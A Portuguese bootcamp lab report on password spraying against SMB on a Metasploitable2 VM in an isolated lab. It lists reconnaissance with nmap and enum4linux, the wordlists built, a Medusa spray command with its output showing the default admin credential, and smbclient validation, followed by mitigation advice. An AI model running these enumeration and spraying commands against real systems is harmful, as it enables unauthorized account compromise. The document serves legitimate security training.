# Relatório de Teste de Intrusão — Ataque de Força Bruta e Password Spraying via SMB

**Bootcamp:** Santander - Cibersegurança do Zero a prática
**Desafio:** Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux — DIO
**Autor:** Rafael Arão Queiroz
**Data:** 07/12/2026

---

## 1. Objetivo
 
Simular, em ambiente controlado e isolado, um cenário de ataque de **enumeração e password spraying** contra o serviço SMB de uma máquina intencionalmente vulnerável (Metasploitable2), utilizando a ferramenta **Medusa**, a fim de exercitar técnicas ofensivas básicas e, a partir dos resultados, propor medidas de mitigação.
 
## 2. Escopo e Ambiente Autorizado
 
> **Aviso:** todos os testes descritos neste documento foram executados exclusivamente em um laboratório pessoal, isolado da internet, com máquinas virtuais criadas para fins educacionais. Nenhuma técnica aqui descrita deve ser aplicada contra sistemas de terceiros sem autorização formal e explícita.
 
| Papel | Sistema | Endereço IP | Função |
|---|---|---|---|
| Atacante | Kali Linux | `192.168.56.102` | Execução das ferramentas de reconhecimento e ataque |
| Alvo | Metasploitable2 | `192.168.56.101` | Máquina intencionalmente vulnerável |
 
**Topologia de rede:** as duas VMs foram configuradas no VirtualBox em modo **Host-Only Adapter**, garantindo que o tráfego de ataque fique confinado à rede virtual local, sem qualquer rota para a internet ou para a rede física do host.
 
## 3. Reconhecimento (Information Gathering)
 
### 3.1 Verificação de conectividade
 
```bash
ping -c 3 192.168.56.101
```
 
Confirma que o alvo está ativo e acessível na rede host-only antes de iniciar qualquer varredura, evitando gastar tempo em um IP incorreto ou inacessível.
 
### 3.2 Varredura de portas e serviços (Nmap)
 
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
 
A flag `-sV` identifica a versão dos serviços em execução em cada porta. As portas escolhidas correspondem aos serviços de interesse do desafio: **21 (FTP)**, **22 (SSH)**, **80 (HTTP/DVWA)** e **139/445 (NetBIOS/SMB)**. O resultado confirmou o serviço Samba ativo, validando o SMB como vetor de ataque escolhido.
 
## 4. Enumeração de Usuários via SMB
 
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
 
A flag `-a` executa todas as checagens de enumeração disponíveis (sessões nulas, usuários, grupos, políticas de senha, shares, etc.). O `tee` grava a saída em `enum4_output.txt` ao mesmo tempo em que exibe no terminal, preservando evidência para o relatório.
 
```bash
less enum4_output.txt
```
 
Usado para inspecionar o arquivo e extrair manualmente os nomes de usuários válidos retornados pela enumeração SMB (sessão nula/anônima habilitada no Samba do Metasploitable2), que alimentaram a wordlist de usuários do passo seguinte.
 
## 5. Construção das Wordlists
 
### 5.1 Wordlist de usuários
 
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```
 
Lista criada a partir dos nomes de usuário identificados na enumeração com `enum4linux`.
 
### 5.2 Wordlist de senhas (spray)
 
```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```
 
Lista com senhas fracas/comuns, pensada para um ataque de **password spraying**: ao invés de testar várias senhas contra um único usuário (brute force clássico, que gera muitas tentativas falhas na mesma conta e tende a disparar bloqueios), testa-se a **mesma senha contra vários usuários**. Essa abordagem reduz a quantidade de tentativas por conta — dificultando a detecção por políticas de lockout — e explora o fato de que, em um conjunto de usuários, é comum que ao menos um tenha configurado uma senha fraca ou padrão.
 
## 6. Execução do Ataque (Medusa)
 
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
 
| Parâmetro | Função |
|---|---|
| `-h` | IP do host alvo |
| `-U` | Arquivo com a lista de usuários |
| `-P` | Arquivo com a lista de senhas |
| `-M smbnt` | Módulo do Medusa para autenticação SMB/NetBIOS |
| `-t 2` | Número de tentativas de login simultâneas por host (mantido baixo para reduzir ruído e agressividade do teste) |
| `-T 50` | Número de hosts testados em paralelo (relevante principalmente em varreduras com múltiplos alvos; aqui mantido apenas por padrão, já que há somente um host) |
 
**Resultado:** das 12 combinações testadas (3 usuários × 4 senhas), o Medusa encontrou uma credencial válida com acesso administrativo:
 
```
2026-12-07 17:33:18 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 1 complete) User: msfadmin (2 of 3, 1 complete) Password: msfadmin (4 of 4 complete)
2026-12-07 17:33:18 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```
 
A credencial `msfadmin:msfadmin` obteve acesso ao share administrativo **ADMIN$**, ou seja, além de credencial fraca/padrão, a conta comprometida possui privilégios administrativos no SMB — agravando a severidade do achado.
 
![Execução do Medusa com credencial encontrada](evidencias/medusa.png)
 
## 7. Validação do Acesso Obtido
 
```bash
smbclient -L //192.168.56.101 -U msfadmin
```
 
Com a credencial válida, o `smbclient` foi usado para listar os compartilhamentos (`-L`) disponíveis na máquina alvo autenticando como o usuário encontrado, confirmando que o acesso concedido pela credencial é real e utilizável — e não apenas um falso positivo do Medusa.
 
```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin        Disk      Home Directories
 
        Server               Comment
        ---------            -------
        Workgroup            Master
        WORKGROUP            METASPLOITABLE
```
 
A listagem confirma autenticação bem-sucedida e acesso aos shares do alvo, incluindo o diretório home do próprio usuário (`msfadmin`) e os shares administrativos (`ADMIN$`, `IPC$`).
 
![Validação de acesso via smbclient](evidencias/smbclient.png)
 
## 8. Recomendações de Mitigação
 
- **Política de senhas forte:** eliminar senhas padrão/fracas (`123456`, `password`, nome do próprio usuário) e exigir complexidade mínima em todas as contas de serviço.
- **Bloqueio de contas (account lockout):** configurar limite de tentativas falhas antes de bloquear temporariamente a conta, dificultando ataques de força bruta e spraying.
- **Restringir sessões nulas/anônimas no Samba:** definir `restrict anonymous = 2` e desabilitar enumeração anônima de usuários/shares, impedindo o reconhecimento via `enum4linux` sem autenticação.
- **Segmentação de rede:** expor SMB (139/445) apenas para hosts que realmente precisam do serviço, nunca para redes externas ou não confiáveis.
- **Desabilitar SMBv1 e habilitar assinatura SMB (SMB signing):** reduz superfície de ataque e previne ataques de relay/MITM.
- **Monitoramento e alertas:** registrar e alertar sobre múltiplas tentativas de autenticação falhas em curto intervalo, especialmente padrões de spraying (muitos usuários, poucas tentativas cada).
- **MFA onde suportado:** adicionar segundo fator de autenticação em serviços que permitam, reduzindo o impacto de uma senha comprometida.
- **Atualização e hardening do serviço:** manter o Samba e demais serviços atualizados (o Metasploitable2 é deliberadamente desatualizado para fins didáticos; em produção isso deve ser evitado).
- **Princípio do menor privilégio:** revisar por que uma conta comum (`msfadmin`) possui acesso ao share administrativo `ADMIN$`, restringindo privilégios administrativos a contas estritamente necessárias.
 
## 9. Conclusão
 
O teste demonstrou, na prática, como contas com senhas fracas e enumeração anônima habilitada no SMB tornam um ataque de password spraying viável e rápido de executar, mesmo com wordlists pequenas. A combinação de enumeração prévia (`enum4linux`) com um ataque direcionado (`Medusa`) resultou no comprometimento de uma conta com acesso administrativo, evidenciando a importância de medidas básicas de hardening — política de senhas, bloqueio de contas, restrição de enumeração anônima e princípio do menor privilégio — como primeira linha de defesa contra esse tipo de ataque.
 
## 10. Certificado de Conclusão
 
Certificado emitido pela DIO referente ao projeto "Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux" (2h), concluído em 07/12/2026.
 
![Certificado de conclusão - DIO](certificado/certificado-dio.png)
 
PDF original: [`certificado/certificado-dio.pdf`](certificado/certificado-dio.pdf)
 